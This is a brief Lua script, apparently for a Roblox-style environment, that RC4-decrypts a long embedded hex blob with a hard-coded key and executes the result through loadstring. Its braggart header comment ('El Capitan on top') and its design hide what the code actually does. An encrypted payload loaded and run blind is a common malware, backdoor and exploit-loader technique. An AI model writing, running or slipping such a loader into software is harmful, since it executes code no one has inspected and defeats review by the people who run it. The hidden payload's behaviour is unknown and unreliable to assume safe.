--[[ ⚓ El Capitan on top ]]
local k="759f3fd9c56b6a9a339d66c99d02bb39a63639da700742d59f289eb72ab183a8"
local d="c19517e5bdb07571847605e5c3f37a59c3f30453e304e7ddb6d172c777f74aa92d08a6c4b5a2d84512b1542dcd4f1bf27ab2ec8a4bb7c28fe066135f0d64db1dc3ec8cdbaf168e0bf5cf78d0c767073c8dc75e7b8e8eedb4758b87a5a789810a0b3f4e48ba01e1c80c97a7587b18bf400038222831a8b74509a46069ff0211ba921091e25402096d2db66ea676276bf2b2475ea14f3d672caab5e9ff1eecf67cbe8abb629df97df332b74ca294fda9611b78ead016375ae8d0e6c12593d12def7116367d58d29c2b0088c0511373c5e98b3334c29f16830ebfd558dba98770901428c6863747f740ffc261d8d8d717a34cb0195db50151982460e665016c1d89903de3ce6979729c8af7ddb8c5ad0767efa404099a2b3b5cc6e243e21fb88cbfe25b"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
